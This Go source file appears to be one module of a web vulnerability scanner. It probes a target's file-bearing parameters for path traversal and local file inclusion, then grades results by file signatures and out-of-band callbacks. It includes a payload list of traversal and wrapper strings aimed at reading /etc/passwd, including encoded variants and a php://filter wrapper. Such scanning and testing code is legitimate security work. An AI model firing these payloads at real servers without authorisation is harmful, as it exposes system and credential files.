package main

// Path-traversal / local-file-inclusion oracle. Traversal and wrapper variants
// are URL-encoded by net/url. VERIFIED requires a container-sourced collaborator
// hit matching the injected per-run token; a file signature alone is only
// SUSPECTED. No filesystem read is performed by the engine.

import (
	"context"
	"fmt"
	"strings"
	"time"
)

var lfiSignatures = []string{
	"LFI-CONFIRMED", "root:x:0:0:root:/root:", "daemon:x:1:1:",
	"[boot loader]", "boot-loader", "windows/system32/drivers/etc/hosts",
	"<?php", "J2EE decoding failed", "WEB-INF/web.xml",
}

var lfiParams = []string{"file", "path", "page", "template", "document", "doc", "include", "read", "asset"}

var lfiPayloads = []string{
	"../../etc/passwd",
	"..%2f..%2fetc%2fpasswd",
	"%2e%2e%2f%2e%2e%2fetc%2fpasswd",
	"%252e%252e%252fetc%252fpasswd",
	"....//....//etc/passwd",
	"file:///etc/passwd",
	"php://filter/convert.base64-encode/resource=/etc/passwd",
}

type lfiOracle struct{}

func (lfiOracle) ID() string { return "oracle-lfi" }

func (lfiOracle) ProbeCost() int { return 4 }

func (lfiOracle) Verify(ctx context.Context, c *Case) OracleResult {
	if c == nil {
		return OracleResult{Status: VerdictRejected, Confidence: 0.9, Evidence: []Evidence{}}
	}
	token := m3RandomToken("aegis-oob-")
	if c.M3 != nil && strings.TrimSpace(c.M3.PayloadToken) != "" {
		token = strings.TrimSpace(c.M3.PayloadToken)
	}
	probes := m3Probes(c)
	if len(probes) == 1 && c.Client != nil && c.SurfaceMap != nil {
		var err error
		probes, err = lfiReplay(ctx, c, token)
		if err != nil {
			return OracleResult{Status: VerdictRejected, Confidence: 0.9,
				Evidence: []Evidence{m3Evidence("lfi", "replay-failed", "", err.Error())}}
		}
	}
	signature := lfiVerdict(probes)
	candidates := []OracleResult{signature}
	if oob := lfiOOBVerdict(c, token, signature.Status == VerdictSuspected); oob.Status != VerdictRejected {
		candidates = append(candidates, oob)
	}
	return m3Best(candidates)
}

func lfiVerdict(probes []M3Probe) OracleResult {
	baseline := ""
	for _, p := range probes {
		if strings.Contains(strings.ToLower(p.Label), "baseline") {
			baseline = m3Body(p.Response)
			break
		}
	}
	for _, p := range probes {
		if strings.Contains(strings.ToLower(p.Label), "baseline") {
			continue
		}
		status := p.Status
		if status == 0 {
			status = m3StatusText(p.Response)
		}
		if status != 0 && (status < 200 || status > 299) {
			continue
		}
		body := m3Body(p.Response)
		if m3HasAny(body, lfiSignatures) && !m3HasAny(baseline, lfiSignatures) {
			return OracleResult{
				Status: VerdictSuspected, Confidence: 0.72,
				Evidence: []Evidence{m3Evidence("lfi-file-signature-unconfirmed", p.Label, p.Request, p.Response)},
			}
		}
	}
	return OracleResult{Status: VerdictRejected, Confidence: 0.9, Evidence: []Evidence{}}
}

func lfiOOBVerdict(c *Case, token string, signature bool) OracleResult {
	target, targetOK, anyHit, anyOK := m3OOBEvidence(c, token, 800*time.Millisecond)
	if targetOK {
		path := m3WriteCollabEvidence(c, "collab-target-lfi", target)
		if path == "" {
			path = target.Path
		}
		return OracleResult{
			Status: VerdictVerified, Confidence: 0.98,
			Evidence: []Evidence{m3Evidence("lfi-collab-target", path, target.Path, fmt.Sprintf("%+v", target))},
		}
	}
	if signature || anyOK {
		artifact := "no target callback"
		if anyOK {
			artifact = "selftest-only callback: " + anyHit.Kind
		}
		return OracleResult{
			Status: VerdictSuspected, Confidence: 0.72,
			Evidence: []Evidence{m3Evidence("lfi-oob-unconfirmed", artifact, "", artifact)},
		}
	}
	return OracleResult{Status: VerdictRejected, Confidence: 0.9, Evidence: []Evidence{}}
}

func lfiReplay(ctx context.Context, c *Case, token string) ([]M3Probe, error) {
	s, ok := m3Surface(c)
	if !ok {
		return nil, fmt.Errorf("lfi: no evidence surface")
	}
	names := m3QueryCandidates(s, lfiParams)
	if len(names) == 0 {
		return nil, fmt.Errorf("lfi: no observed file-bearing parameter")
	}
	param := names[0]
	probes := []M3Probe{}
	send := func(label, value string) error {
		target, body := m3SetParam(s, s.Method, param, value)
		r, err := m3Replay(ctx, c, s.Method, target, body, nil, label)
		if err != nil {
			return err
		}
		probes = append(probes, m3Record(c, label, value, r))
		return nil
	}
	if err := send("baseline", "readme.txt"); err != nil {
		return probes, err
	}
	for i, value := range lfiPayloads {
		if err := send(fmt.Sprintf("traversal-%d", i+1), value); err != nil {
			return probes, err
		}
	}
	if u, ok := m3CollabURL(c, token); ok {
		if err := send("collab-oob", u); err != nil {
			return probes, err
		}
	}
	return probes, nil
}

func init() { Register(lfiOracle{}) }
